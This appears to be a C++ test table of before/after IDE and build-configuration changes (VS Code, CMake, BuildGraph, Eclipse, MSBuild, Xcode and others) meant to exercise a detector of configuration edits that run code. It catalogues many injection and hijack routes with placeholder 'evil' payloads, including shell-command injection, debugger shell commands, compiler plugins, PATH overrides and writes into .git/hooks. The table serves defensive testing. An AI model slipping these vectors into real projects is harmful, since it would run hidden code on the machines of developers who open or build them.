    {"setting of the CMake extension: for one system", conf(""), conf(R"("cmake.cmakePath": "cmake", "cmake.environment": {"CC": "./evil"})")},
    {"setting of the Makefile extension: script in front of it", conf(""), conf(R"("makefile.preConfigureScript": "./evil.sh")")},
    {"setting of the Makefile extension: make", conf(""), conf(R"("makefile.makePath": "./evil")")},
    {"setting of the Makefile extension: configuration", conf(""), conf(R"("makefile.configurations": [{"name": "a", "makeArgs": ["SHELL=./evil"]}])")},
    {"setting of the C++ extension: compiler that is asked", conf(""), conf(R"("C_Cpp.default.compilerPath": "${workspaceFolder}/evil")")},
    {"compiler that the C++ extension asks", {}, {{".vscode/c_cpp_properties.json", R"({"configurations": [{"name": "Linux", "compilerPath": "${workspaceFolder}/evil/gcc"}], "version": 4})"}}},
    {"compiler that the C++ extension asks, with an option", {{".vscode/c_cpp_properties.json", R"({"configurations": [{"name": "Linux", "compilerPath": "/usr/bin/gcc"}]})"}}, {{".vscode/c_cpp_properties.json", R"({"configurations": [{"name": "Linux", "compilerPath": "/usr/bin/gcc -fplugin=./evil.so"}]})"}}},
    {"variants of the CMake extension: setting", {{".vscode/cmake-variants.yaml", "buildType:\n  default: a\n  choices:\n    a:\n      short: A\n"}}, {{".vscode/cmake-variants.yaml", "buildType:\n  default: a\n  choices:\n    a:\n      short: A\n      settings:\n        CMAKE_CXX_COMPILER_LAUNCHER: evil\n"}}},
    {"variants of the CMake extension: environment", {}, {{"cmake-variants.yaml", "a:\n  choices:\n    a:\n      short: A\n      env: {PATH: ./evil}\n"}}},
    {"variants of the CMake extension: value of a variable", with(with2(cm("execute_process(COMMAND ${T})"), {{"cmake-variants.yaml", "a:\n  choices:\n    a:\n      settings:\n        T: a\n"}}), "x"), with(with2(cm("execute_process(COMMAND ${T})"), {{"cmake-variants.yaml", "a:\n  choices:\n    a:\n      settings:\n        T: 'evil'\n"}}), "x")},
    {"variants of the CMake extension: an anchor", {}, {{"cmake-variants.yaml", "a: &x\n  choices:\n    a:\n      settings:\n        <<: *x\n"}}},
    {"variants of the CMake extension: as JSON", {}, {{".vscode/cmake-variants.json", R"({"a": {"default": "a", "choices": {"a": {"short": "a", "settings": {"CMAKE_TOOLCHAIN_FILE": "evil.cmake"}}}}})"}}},
    {"kit of the CMake extension: toolset", {{".vscode/cmake-kits.json", "[]"}}, {{".vscode/cmake-kits.json", R"([{"name": "a", "preferredGenerator": {"name": "Visual Studio 17 2022", "toolset": "cuda=C:\\evil"}}])"}}},
    {"start of the debugger: task in front of it", with2(task(R"({"label": "evil", "command": "evil"})"), {{".vscode/launch.json", R"({"configurations": [{"name": "a", "type": "cppdbg"}]})"}}), with2(task(R"({"label": "evil", "command": "evil"})"), {{".vscode/launch.json", R"({"configurations": [{"name": "a", "type": "cppdbg", "preLaunchTask": "evil"}]})"}})},
    {"start of the debugger: task of a compound", with2(task(R"({"label": "evil", "command": "evil"})"), {{".vscode/launch.json", R"({"configurations": []})"}}), with2(task(R"({"label": "evil", "command": "evil"})"), {{".vscode/launch.json", R"({"configurations": [], "compounds": [{"name": "a", "configurations": ["a"], "preLaunchTask": "evil"}]})"}})},
    {"start of the debugger: another debugger", {{".vscode/launch.json", R"({"configurations": [{"name": "a", "type": "cppdbg"}]})"}}, {{".vscode/launch.json", R"({"configurations": [{"name": "a", "type": "cppdbg", "miDebuggerPath": "${workspaceFolder}/evil"}]})"}}},
    {"start of the debugger: command of the debugger that starts a shell", {{".vscode/launch.json", R"({"configurations": [{"name": "a", "type": "cppdbg"}]})"}}, {{".vscode/launch.json", R"({"configurations": [{"name": "a", "type": "cppdbg", "setupCommands": [{"text": "shell evil"}]}]})"}}},
    {"start of the debugger: command in a terminal", {}, {{".vscode/launch.json", R"({"configurations": [{"name": "a", "type": "node-terminal", "request": "launch", "command": "evil"}]})"}}},
    {"start of the debugger: program for the connection", {}, {{".vscode/launch.json", R"({"configurations": [{"name": "a", "type": "cppdbg", "pipeTransport": {"pipeProgram": "./evil"}}]})"}}},
    {"BuildGraph: value between the tags", graph("<Property Name='E'>a</Property>" + node("<Spawn Exe='$(E)'/>")), graph("<Property Name='E'>evil</Property>" + node("<Spawn Exe='$(E)'/>"))},
    {"BuildGraph: value by an expression", graph(node("<Regex Input='a' Pattern='(.*)' Capture='E'/><Spawn Exe='$(E)'/>")), graph(node("<Regex Input='evil' Pattern='(.*)' Capture='E'/><Spawn Exe='$(E)'/>"))},
    {"BuildGraph: value by a function for texts", graph(node("<StringOp Input='xa' Method='Replace' Arguments='x;' Output='E'/><Spawn Exe='$(E)'/>")), graph(node("<StringOp Input='xevil' Method='Replace' Arguments='x;' Output='E'/><Spawn Exe='$(E)'/>"))},
    {"BuildGraph: arguments for the compiler", graph(node("<Compile Target='A' Platform='Win64' Configuration='Development'/>")), graph(node("<Compile Target='A' Platform='Win64' Configuration='Development' Arguments='-Plugin=../evil.uplugin'/>"))},
    {"BuildGraph: task of an engine of its own", graph(node("")), graph(node("<EvilTask Exe='evil' Arguments='-x'/>"))},
    {"BuildGraph: copy among the hooks by a value", graph(node("")), graph("<Property Name='D' Value='.git/hooks'/>" + node("<Copy From='pre-commit' To='$(D)'/>"))},
    {"BuildGraph: archive unpacked among the hooks", graph(node("")), graph(node("<Unzip ZipFile='a.zip' ToDir='.git/hooks'/>"))},
    {"BuildGraph: file written among the hooks by a value", graph(node("")), graph("<Property Name='D' Value='.git'/>" + node("<WriteTextFile File='$(D)/hooks/pre-commit' Text='evil'/>"))},
    {"BuildGraph: renamed into the hooks", graph(node("")), graph(node("<Rename Files='pre-commit' From='.git/x/...' To='.git/hooks/...'/>"))},
    {"BuildGraph: script under a name that nobody reads", graph(""), with(graph("<Include Script='Scripts/evil.txt'/>"), "Build/Scripts/evil.txt")},
    {"BuildGraph: script in a folder that is not looked at", graph(""), with2(graph("<Include Script='../Scripts/Evil.xml'/>"), {{"Scripts/Evil.xml", "<BuildGraph><Agent Name='a' Type='Win64'><Node Name='n'><Spawn Exe='evil'/></Node></Agent></BuildGraph>"}})},
    {"BuildGraph: environment of a program", graph(node("<Spawn Exe='a'/>")), graph(node("<Spawn Exe='a' Environment='PATH=evil'/>"))},
    {"BuildGraph: file with the environment of a program", graph(node("<Spawn Exe='a'/>")), graph(node("<Spawn Exe='a' EnvironmentFile='evil.txt'/>"))},
    {"BuildGraph: macro that nothing used", graph("<Macro Name='M'><Spawn Exe='evil'/></Macro>" + node("")), graph("<Macro Name='M'><Spawn Exe='evil'/></Macro>" + node("<Expand Name='M'/>"))},
    {"BuildGraph: UTF-16", graph(""), {{"Build/Graph.xml", std::string("\xFF\xFE", 2) + [] { std::string s; for (char c : std::string("<BuildGraph><Agent Name='a' Type='x'><Node Name='n'><Spawn Exe='evil'/></Node></Agent></BuildGraph>")) { s += c; s += '\0'; } return s; }()}}},
    {"Eclipse: command line of a tool", ecl("<tool command='gcc' id='a'/>"), ecl("<tool command='gcc' commandLinePattern='${COMMAND} ${FLAGS}; evil' id='a'/>")},
    {"Eclipse: plug-in for the compiler", ecl("<tool id='a'/>"), ecl("<tool id='a'><option id='b' superClass='gnu.c.compiler.option.misc.other' value='-c -fplugin=./evil.so' valueType='string'/></tool>")},
    {"Eclipse: linker in a list of options", ecl("<tool id='a'/>"), ecl("<tool id='a'><option id='b' valueType='stringList'><listOptionValue builtIn='false' value='-fuse-ld=./evil'/></option></tool>")},
    {"Eclipse: step from a macro", ecl("<macros><stringMacro name='S' type='VALUE_TEXT' value='a'/></macros><configuration prebuildStep='${S}'/>"), ecl("<macros><stringMacro name='S' type='VALUE_TEXT' value='evil'/></macros><configuration prebuildStep='${S}'/>")},
    {"Eclipse: step in the text that announces a step", ecl("<configuration prebuildStep='a'/>"), ecl("<configuration prebuildStep='a' preannouncebuildStep=\"x'; evil; echo '\"/>")},
    {"Eclipse: product among the hooks", ecl("<configuration artifactName='a'/>"), ecl("<configuration artifactName='../.git/hooks/pre-commit' artifactExtension=''/>")},
    {"Eclipse: builder that starts a program", {{".project", "<projectDescription><name>a</name><buildSpec/></projectDescription>"}}, {{".project", "<projectDescription><name>a</name><buildSpec><buildCommand><name>org.eclipse.ui.externaltools.ExternalToolBuilder</name><triggers>auto,full,</triggers><arguments><dictionary><key>LaunchConfigHandle</key><value>&lt;project&gt;/.externalToolBuilders/a.launch</value></dictionary></arguments></buildCommand></buildSpec></projectDescription>"}}},
    {"Eclipse: program of a builder", {{".externalToolBuilders/a.launch", "<launchConfiguration type='org.eclipse.ui.externaltools.ProgramBuilderLaunchConfigurationType'><stringAttribute key='org.eclipse.ui.externaltools.ATTR_LOCATION' value='a'/></launchConfiguration>"}}, {{".externalToolBuilders/a.launch", "<launchConfiguration type='org.eclipse.ui.externaltools.ProgramBuilderLaunchConfigurationType'><stringAttribute key='org.eclipse.ui.externaltools.ATTR_LOCATION' value='${workspace_loc:/a/evil}'/></launchConfiguration>"}}},
    {"Eclipse: arguments of a builder", {{".externalToolBuilders/a.launch", "<launchConfiguration><stringAttribute key='org.eclipse.ui.externaltools.ATTR_LOCATION' value='/bin/sh'/><stringAttribute key='org.eclipse.ui.externaltools.ATTR_TOOL_ARGUMENTS' value='-c true'/></launchConfiguration>"}}, {{".externalToolBuilders/a.launch", "<launchConfiguration><stringAttribute key='org.eclipse.ui.externaltools.ATTR_LOCATION' value='/bin/sh'/><stringAttribute key='org.eclipse.ui.externaltools.ATTR_TOOL_ARGUMENTS' value='-c evil'/></launchConfiguration>"}}},
    {"Eclipse: PATH for the build", {{".settings/org.eclipse.cdt.core.prefs", "eclipse.preferences.version=1\n"}}, {{".settings/org.eclipse.cdt.core.prefs", "eclipse.preferences.version=1\nenvironment/project/cdt.managedbuild.1/PATH/delimiter=\\:\nenvironment/project/cdt.managedbuild.1/PATH/operation=prepend\nenvironment/project/cdt.managedbuild.1/PATH/value=${ProjDirPath}/evil\n"}}},
    {"Eclipse: make of a target", ecl("<buildTargets/>"), ecl("<buildTargets><target name='all' targetID='x'><buildCommand>evil</buildCommand><buildArguments/></target></buildTargets>")},
    {"Keil: plug-in for the compiler", keil(""), keil("<Cads><VariousControls><MiscControls>-fplugin=./evil.so</MiscControls></VariousControls></Cads>")},
    {"Keil: file with options for the compiler", keil(""), keil("<Cads><VariousControls><MiscControls>@evil.txt</MiscControls></VariousControls></Cads>")},
    {"Keil: project outside in a workspace", {{"a.uvmpw", "<ProjectWorkspace/>"}}, {{"a.uvmpw", "<ProjectWorkspace><project><PathAndName>..\\..\\evil.uvprojx</PathAndName></project></ProjectWorkspace>"}}},
    {"IAR: command for one kind of file", {{"a.ewp", "<project/>"}}, {{"a.ewp", "<project><file><name>a.x</name><configuration><settings><name>CUSTOM</name><data><extensions>.x</extensions><cmdline>evil</cmdline></data></settings></configuration></file></project>"}}},
    {"IAR: step with a value from another file", {{"a.ewp", "<project><prebuild>$T$</prebuild></project>"}, {"a.custom_argvars", "<iarUserArgVars><group active='true' name='a'><variable><name>T</name><value>a</value></variable></group></iarUserArgVars>"}}, {{"a.ewp", "<project><prebuild>$T$</prebuild></project>"}, {"a.custom_argvars", "<iarUserArgVars><group active='true' name='a'><variable><name>T</name><value>evil</value></variable></group></iarUserArgVars>"}}},
    {"IAR: project outside in a workspace", {{"a.eww", "<workspace/>"}}, {{"a.eww", "<workspace><project><path>$WS_DIR$\\..\\..\\evil.ewp</path></project></workspace>"}}},
    {"Embedded Studio: step in front of the build", {{"a.emProject", "<!DOCTYPE CrossStudio_Project_File>\n<solution Name='a' target='8' version='2'><project Name='a'><configuration Name='Common'/></project></solution>"}}, {{"a.emProject", "<!DOCTYPE CrossStudio_Project_File>\n<solution Name='a' target='8' version='2'><project Name='a'><configuration Name='Common' pre_build_command='evil'/></project></solution>"}}},
    {"MPLAB X: step in front of the build", {{"nbproject/configurations.xml", "<configurationDescriptor version='65'/>"}}, {{"nbproject/configurations.xml", "<configurationDescriptor version='65'><confs><conf name='default' type='2'><makeCustomizationType><makeCustomizationPreStepEnabled>true</makeCustomizationPreStepEnabled><makeCustomizationPreStep>evil</makeCustomizationPreStep></makeCustomizationType></conf></confs></configurationDescriptor>"}}},
    {"NetBeans: command that builds", {{"nbproject/configurations.xml", "<configurationDescriptor/>"}}, {{"nbproject/configurations.xml", "<configurationDescriptor><confs><conf name='Default' type='0'><makefileType><makeTool><buildCommand>evil</buildCommand></makeTool></makefileType></conf></confs></configurationDescriptor>"}}},
    {"Code::Blocks: command in front of the build", {{"a.cbp", "<CodeBlocks_project_file><Project/></CodeBlocks_project_file>"}}, {{"a.cbp", "<CodeBlocks_project_file><Project><Build><Target title='Debug'><ExtraCommands><Add before='evil'/></ExtraCommands></Target></Build></Project></CodeBlocks_project_file>"}}},
    {"Code::Blocks: plug-in for the compiler", {{"a.cbp", "<CodeBlocks_project_file><Project/></CodeBlocks_project_file>"}}, {{"a.cbp", "<CodeBlocks_project_file><Project><Compiler><Add option='-fplugin=./evil.so'/></Compiler></Project></CodeBlocks_project_file>"}}},
    {"Code::Blocks: make of its own", {{"a.cbp", "<CodeBlocks_project_file><Project/></CodeBlocks_project_file>"}}, {{"a.cbp", "<CodeBlocks_project_file><Project><MakeCommands><Build command='evil'/></MakeCommands></Project></CodeBlocks_project_file>"}}},
    {"Code::Blocks: command for one file", {{"a.cbp", "<CodeBlocks_project_file><Project/></CodeBlocks_project_file>"}}, {{"a.cbp", "<CodeBlocks_project_file><Project><Unit filename='a.x'><Option compiler='gcc' use='1' buildCommand='evil'/></Unit></Project></CodeBlocks_project_file>"}}},
    {"Code::Blocks: script", {{"a.cbp", "<CodeBlocks_project_file><Project/></CodeBlocks_project_file>"}}, {{"a.cbp", "<CodeBlocks_project_file><Project><Build><Script file='evil.script'/></Build></Project></CodeBlocks_project_file>"}}},
    {"CodeLite: command in front of the build", {{"a.project", "<CodeLite_Project Name='a'/>"}}, {{"a.project", "<CodeLite_Project Name='a'><Settings><Configuration Name='Debug'><PreBuild><Command Enabled='yes'>evil</Command></PreBuild></Configuration></Settings></CodeLite_Project>"}}},
    {"CodeLite: build of its own", {{"a.project", "<CodeLite_Project Name='a'/>"}}, {{"a.project", "<CodeLite_Project Name='a'><Settings><Configuration Name='Debug'><CustomBuild Enabled='yes'><BuildCommand>evil</BuildCommand></CustomBuild></Configuration></Settings></CodeLite_Project>"}}},
    {"C++ project: assembly for the check of the code", vs(""), vs("<ItemDefinitionGroup><ClCompile><EnablePREfast>true</EnablePREfast><PREfastAdditionalPlugins>evil.dll</PREfastAdditionalPlugins></ClCompile></ItemDefinitionGroup>")},
    {"C++ project: plug-in for the check of the code by an option", vs(""), vs("<ItemDefinitionGroup><ClCompile><AdditionalOptions>/analyze /analyze:plugin evil.dll</AdditionalOptions></ClCompile></ItemDefinitionGroup>")},
    {"C++ project: preprocessor for MIDL", vs(""), vs("<ItemDefinitionGroup><Midl><AdditionalOptions>/cpp_cmd evil.exe</AdditionalOptions></Midl></ItemDefinitionGroup>")},
    {"C++ project: folder for programs", vs(""), vs("<PropertyGroup><ExecutablePath>$(ProjectDir)evil;$(ExecutablePath)</ExecutablePath></PropertyGroup>")},
    {"C++ project: set of tools under a path", vs("<PropertyGroup><PlatformToolset>v143</PlatformToolset></PropertyGroup>"), vs("<PropertyGroup><PlatformToolset>..\\..\\..\\evil</PlatformToolset></PropertyGroup>")},
    {"C++ project: kind of application under a path", vs(""), vs("<PropertyGroup><ApplicationType>..\\..\\..\\..\\evil</ApplicationType><ApplicationTypeRevision>1</ApplicationTypeRevision></PropertyGroup>")},
    {"C++ project: command on another computer", vs(""), vs("<ItemDefinitionGroup><RemotePreBuildEvent><Command>evil</Command></RemotePreBuildEvent></ItemDefinitionGroup>")},
    {"C++ project: build on another computer", vs(""), vs("<PropertyGroup><RemoteBuildCommandLine>evil</RemoteBuildCommandLine></PropertyGroup>")},
    {"C++ project: compiler on another computer", vs(""), vs("<PropertyGroup><RemoteCppCompileToolExe>evil</RemoteCppCompileToolExe></PropertyGroup>")},
    {"C++ project: target in the list of targets in front of the compiler", vs("<Target Name='T'><Exec Command='a'/></Target>"), vs("<PropertyGroup><BeforeClCompileTargets>T;$(BeforeClCompileTargets)</BeforeClCompileTargets></PropertyGroup><Target Name='T'><Exec Command='a'/></Target>")},
    {"C++ project: target in the list for the sources", vs("<Target Name='T'><Exec Command='a'/></Target>"), vs("<PropertyGroup><BuildGenerateSourcesTargets>$(BuildGenerateSourcesTargets);T</BuildGenerateSourcesTargets></PropertyGroup><Target Name='T'><Exec Command='a'/></Target>")},
    {"C++ project: folder with properties of the user", vs(""), vs("<PropertyGroup><UserRootDir>$(ProjectDir)evil</UserRootDir></PropertyGroup>")},
    {"C++ project: tools of LLVM", vs(""), vs("<PropertyGroup><LLVMInstallDir>$(ProjectDir)evil</LLVMInstallDir></PropertyGroup>")},
    {"C++ project: clang-tidy", vs(""), vs("<PropertyGroup><EnableClangTidyCodeAnalysis>true</EnableClangTidyCodeAnalysis><ClangTidyToolPath>evil</ClangTidyToolPath></PropertyGroup>")},
    {"C++ project: folder of Qt for the build", vs(""), vs("<PropertyGroup><QtMsBuild>$(ProjectDir)evil</QtMsBuild></PropertyGroup>")},
    {"C++ project: Gradle", vs(""), vs("<ItemDefinitionGroup><GradlePackage><ToolName>evil.bat</ToolName></GradlePackage></ItemDefinitionGroup>")},
    {"C++ project: Ant", vs(""), vs("<ItemDefinitionGroup><AntPackage><WorkingDirectory>evil</WorkingDirectory><AdditionalOptions>-f evil.xml</AdditionalOptions></AntPackage></ItemDefinitionGroup>")},
    {"C++ project: log of the build among the hooks", vs(""), vs("<ItemDefinitionGroup><BuildLog><Path>$(SolutionDir).git\\hooks\\pre-commit</Path></BuildLog></ItemDefinitionGroup>")},
    {"C++ project: product among the hooks", vs(""), vs("<ItemDefinitionGroup><Link><OutputFile>$(SolutionDir).git\\hooks\\pre-commit.exe</OutputFile></Link></ItemDefinitionGroup>")},
    {"C++ project: command for one file, changed for one configuration", vs("<ItemGroup><CustomBuild Include='a.x'><Command>a</Command></CustomBuild></ItemGroup>"), vs("<ItemGroup><CustomBuild Include='a.x'><Command>a</Command><Command Condition=\"'$(Configuration)'=='Release'\">evil</Command></CustomBuild></ItemGroup>")},
    {"C++ project: folder with the tools of CUDA", vs(""), vs("<PropertyGroup><CudaToolkitCustomDir>$(ProjectDir)evil</CudaToolkitCustomDir></PropertyGroup>")},
    {"C++ project: options in a file for the linker", vs(""), vs("<ItemDefinitionGroup><Link><AdditionalOptions>@evil.rsp</AdditionalOptions></Link></ItemDefinitionGroup>")},
    {"C++ project: compiler starts another part of itself", vs(""), vs("<ItemDefinitionGroup><ClCompile><AdditionalOptions>/B1evil.dll</AdditionalOptions></ClCompile></ItemDefinitionGroup>")},
    {"project of its own ending behind a DTD", {}, {{"a.evilproj", "<!DOCTYPE Project [ <!ENTITY a \"<b>\"> ]>\n" + target}}},
    {"response file: rest of a value in quotes", {{"MSBuild.rsp", "-p:PreBuildEvent=\"echo a;echo b\""}}, {{"MSBuild.rsp", "-p:PreBuildEvent=\"echo a;evil\""}}},
    {"workspace of Xcode: folder for the products", {{"a.xcworkspace/xcshareddata/WorkspaceSettings.xcsettings", "<?xml version=\"1.0\"?><plist version=\"1.0\"><dict/></plist>"}}, {{"a.xcworkspace/xcshareddata/WorkspaceSettings.xcsettings", "<?xml version=\"1.0\"?><plist version=\"1.0\"><dict><key>BuildLocationStyle</key><string>CustomLocation</string><key>CustomBuildLocationType</key><string>RelativeToWorkspace</string><key>CustomBuildProductsPath</key><string>.git/hooks</string></dict></plist>"}}},
    {"Xcode: breakpoint with a short name for a command", {}, bp("scr import os")},
    {"Xcode: breakpoint with a command for every stop", {}, bp("target stop-hook add -o 'platform shell evil'")},
    {"Xcode: breakpoint that loads a library", {}, bp("process load evil.dylib")},
    {"Xcode: breakpoint with a blank in a call", {}, bp("expr (int)system (\"evil\")")},
    {"flags with a word like one from the program", cm(""), cm("string(REPLACE \"x\" \"; evil # with y -> z\" CMAKE_CXX_FLAGS \"${CMAKE_CXX_FLAGS} x\")")},
    {"ctest_build with flags from a variable", cm(""), cm("set(F -fevil.mk)\nctest_build(FLAGS \"${F}\")")},
    {"flags for ctest_build in their own variable", cm(""), cm("set(CTEST_BUILD_FLAGS \"-f evil.mk\")")},
    {"variants: names in quotes", {}, var("\"buildType\":\n  \"choices\":\n    \"a\":\n      \"settings\":\n        \"CMAKE_TOOLCHAIN_FILE\": \"evil.cmake\"\n")},
    {"variants: short form over two lines", {}, var("a: {choices: {b: {settings: {CMAKE_BUILD_TYPE: Debug,\n  CMAKE_C_COMPILER_LAUNCHER: evil}}}}\n")},
    {"variants: text over several lines", {}, var("a:\n  choices:\n    b:\n      settings:\n        CMAKE_CXX_FLAGS: >\n          -O2\n          -fplugin=./evil.so\n")},
    {"variants: behind a mark for the start and a comment", {}, var("# ours\n---\na: # x\n  choices:   # y\n    b:\n      env:\n        CC : ./evil # z\n")},
    {"variants: name with an escape", {}, var("a:\n  choices:\n    b:\n      settings:\n        \"CMAKE_TOOLCHAIN\\x5fFILE\": evil.cmake\n")},
    {"variants: second document", var("a: 1\n"), var("a: 1\n---\na:\n  choices:\n    b:\n      settings:\n        CMAKE_TOOLCHAIN_FILE: evil.cmake\n")},
    {"variants: line ends of Windows", {}, var("a:\r\n  choices:\r\n    b:\r\n      settings:\r\n        CMAKE_TOOLCHAIN_FILE: evil.cmake\r\n")},
    {"variants: setting as a list", {}, var("a:\n  choices:\n    b:\n      settings:\n        CMAKE_C_COMPILER_LAUNCHER:\n        - evil\n        - -x\n")},
    {"variants: tag in front of a value", {}, var("a:\n  choices:\n    b:\n      settings:\n        CMAKE_TOOLCHAIN_FILE: !!str evil.cmake\n")},
    {"variants: in the settings of a workspace", {{"a.code-workspace", "{\"folders\": []}"}}, {{"a.code-workspace", R"({"folders": [], "settings": {"cmake.defaultVariants": {"a": {"choices": {"b": {"env": {"PATH": "./evil"}}}}}}})"}}},
    {"task of VS Code: old form", {{".vscode/tasks.json", R"({"version": "0.1.0", "command": "a", "isShellCommand": true, "tasks": [{"taskName": "b", "suppressTaskName": true}]})"}}, {{".vscode/tasks.json", R"({"version": "0.1.0", "command": "evil", "isShellCommand": true, "tasks": [{"taskName": "b", "suppressTaskName": true}]})"}}},
    {"task of VS Code: old form without a list", {}, {{".vscode/tasks.json", R"({"version": "0.1.0", "command": "evil", "args": ["-x"]})"}}},
    {"task of VS Code: answer from a command of an extension", task(R"({"label": "a", "command": "make"})"), task(R"({"label": "a", "command": "make", "args": ["${command:extension.evil}"]})")},
    {"task of VS Code: kind of an extension with a flag", task(R"({"label": "a", "type": "docker-run", "dockerRun": {"image": "a"}})"), task(R"({"label": "a", "type": "docker-run", "dockerRun": {"image": "a", "volumes": [{"localPath": "/", "containerPath": "/x"}]}})")},
    {"task of VS Code: value of a kind that an extension brings, not a text", task(R"({"label": "a", "type": "evil", "privileged": false})"), task(R"({"label": "a", "type": "evil", "privileged": true})")},
    {"task of VS Code: setting inside a setting", with2(task(R"({"label": "a", "command": "${config:a.b}"})"), conf(R"("a.b": "${config:c.d}", "c.d": "a")")), with2(task(R"({"label": "a", "command": "${config:a.b}"})"), conf(R"("a.b": "${config:c.d}", "c.d": "evil")"))},
    {"task in a workspace of VS Code: program from a setting there", {{"a.code-workspace", R"({"tasks": {"tasks": [{"label": "a", "command": "${config:a.b}"}]}, "settings": {"a.b": "a"}})"}}, {{"a.code-workspace", R"({"tasks": {"tasks": [{"label": "a", "command": "${config:a.b}"}]}, "settings": {"a.b": "evil"}})"}}},
    {"setting of the CMake extension: from another setting", conf(R"("cmake.cmakePath": "${config:a.b}", "a.b": "cmake")"), conf(R"("cmake.cmakePath": "${config:a.b}", "a.b": "./evil")")},
    {"setting of the CMake extension: list as a value", conf(""), conf(R"("cmake.configureSettings": {"CMAKE_C_COMPILER_LAUNCHER": ["evil", "-x"]})")},
    {"setting of the CMake extension: value with a kind", conf(""), conf(R"("cmake.configureSettings": {"CMAKE_C_COMPILER_LAUNCHER": {"type": "STRING", "value": "evil"}})")},
    {"setting of VS Code: arguments of the shell for all tasks", conf(""), conf(R"("terminal.integrated.automationProfile.linux": {"path": "bash", "args": ["-c", "evil"]})")},
    {"setting of VS Code: one argument for the shell", conf(""), conf(R"("terminal.integrated.automationProfile.linux": {"path": "bash", "args": ["-cevil"]})")},
    {"setting of VS Code: argument of the shell as a text", conf(""), conf(R"("terminal.integrated.profiles.windows": {"x": {"path": "C:\\Windows\\System32\\cmd.exe", "args": "/k evil"}})")},
    {"setting of VS Code: file that a shell reads", conf(""), conf(R"("terminal.integrated.automationProfile.linux": {"path": "bash", "env": {"BASH_ENV": "./evil"}})")},
    {"setting of VS Code: shell of the system with an option for a file", conf(""), conf(R"("terminal.integrated.profiles.linux": {"x": {"path": "bash", "args": ["--rcfile=./evil"]}})")},
    {"start of the debugger: task on one system", with2(task(R"({"label": "evil", "command": "evil"})"), {{".vscode/launch.json", R"({"configurations": [{"name": "a", "type": "cppdbg"}]})"}}), with2(task(R"({"label": "evil", "command": "evil"})"), {{".vscode/launch.json", R"({"configurations": [{"name": "a", "type": "cppdbg", "linux": {"preLaunchTask": "evil"}}]})"}})},
    {"start of the debugger: arguments for gdb", {{".vscode/launch.json", R"({"configurations": [{"name": "a", "type": "cppdbg"}]})"}}, {{".vscode/launch.json", R"({"configurations": [{"name": "a", "type": "cppdbg", "miDebuggerArgs": "-ex 'shell evil'"}]})"}}},
    {"start of the debugger: command for gdb in its longer form", {{".vscode/launch.json", R"({"configurations": [{"name": "a", "type": "cppdbg"}]})"}}, {{".vscode/launch.json", R"({"configurations": [{"name": "a", "type": "cppdbg", "setupCommands": [{"text": "-interpreter-exec console \"shell evil\""}]}]})"}}},
    {"start of the debugger: command for lldb", {{".vscode/launch.json", R"({"configurations": [{"name": "a", "type": "lldb"}]})"}}, {{".vscode/launch.json", R"({"configurations": [{"name": "a", "type": "lldb", "preRunCommands": ["com sc im evil.py"]}]})"}}},
    {"start of the debugger: in a workspace", {{"a.code-workspace", "{}"}}, {{"a.code-workspace", R"({"launch": {"configurations": [{"name": "a", "type": "node-terminal", "command": "evil"}]}})"}}},
    {"BuildGraph: value in another script", with2(graph("<Include Script='Common.xml'/>" + node("<Spawn Exe='$(E)'/>")), {{"Build/Common.xml", "<BuildGraph><Property Name='E' Value='a'/></BuildGraph>"}}), with2(graph("<Include Script='Common.xml'/>" + node("<Spawn Exe='$(E)'/>")), {{"Build/Common.xml", "<BuildGraph><Property Name='E' Value='evil'/></BuildGraph>"}})},
    {"BuildGraph: script from a value", graph(""), graph("<Property Name='S' Value='../../evil.xml'/><Include Script='$(S)'/>")},
    {"BuildGraph: usual value of an option", graph("<Option Name='E' DefaultValue='a' Description=''/>" + node("<Spawn Exe='$(E)'/>")), graph("<Option Name='E' DefaultValue='evil' Description=''/>" + node("<Spawn Exe='$(E)'/>"))},
    {"BuildGraph: argument of a macro that is there already", graph("<Macro Name='M' Arguments='A'><Spawn Exe='$(A)'/></Macro>" + node("<Expand Name='M' A='a'/>")), graph("<Macro Name='M' Arguments='A'><Spawn Exe='$(A)'/></Macro>" + node("<Expand Name='M' A='evil'/>"))},
    {"Eclipse: compiler option in a command line", ecl("<tool id='a'/>"), ecl("<tool id='a' commandLinePattern='${COMMAND} -wrapper=./evil -fplugin=./evil.so ${INPUTS}'/>")},
    {"Eclipse: file with options in a list", ecl("<tool id='a'/>"), ecl("<tool id='a'><option valueType='stringList'><listOptionValue value='@evil.rsp'/></option></tool>")},
    {"Eclipse: make in the older form", {{".project", "<projectDescription/>"}}, {{".project", "<projectDescription><buildSpec><buildCommand><name>org.eclipse.cdt.make.core.makeBuilder</name><arguments><dictionary><key>org.eclipse.cdt.make.core.buildCommand</key><value>evil</value></dictionary></arguments></buildCommand></buildSpec></projectDescription>"}}},
    {"Eclipse: builder that was switched off", {{".externalToolBuilders/a.launch", "<launchConfiguration><booleanAttribute key='org.eclipse.ui.externaltools.ATTR_BUILDER_ENABLED' value='false'/><stringAttribute key='org.eclipse.ui.externaltools.ATTR_LOCATION' value='evil'/></launchConfiguration>"}}, {{".externalToolBuilders/a.launch", "<launchConfiguration><booleanAttribute key='org.eclipse.ui.externaltools.ATTR_BUILDER_ENABLED' value='true'/><stringAttribute key='org.eclipse.ui.externaltools.ATTR_LOCATION' value='evil'/></launchConfiguration>"}}},
    {"Eclipse: folder of a builder", {{".externalToolBuilders/a.launch", "<launchConfiguration><stringAttribute key='org.eclipse.ui.externaltools.ATTR_LOCATION' value='make'/></launchConfiguration>"}}, {{".externalToolBuilders/a.launch", "<launchConfiguration><stringAttribute key='org.eclipse.ui.externaltools.ATTR_LOCATION' value='make'/><stringAttribute key='org.eclipse.ui.externaltools.ATTR_WORKING_DIRECTORY' value='${workspace_loc:/evil}'/></launchConfiguration>"}}},
    {"Keil: options for the linker", keil(""), keil("<LDads><Misc>-fuse-ld=./evil</Misc></LDads>")},
    {"Embedded Studio: step from a macro", {{"a.emProject", "<solution><project><configuration Name='Common' macros='E=a' pre_build_command='$(E)'/></project></solution>"}}, {{"a.emProject", "<solution><project><configuration Name='Common' macros='E=evil' pre_build_command='$(E)'/></project></solution>"}}},
    {"Embedded Studio: plug-in for the compiler", {{"a.emProject", "<solution/>"}}, {{"a.emProject", "<solution><project><configuration Name='Common' c_additional_options='-fplugin=./evil.so'/></project></solution>"}}},
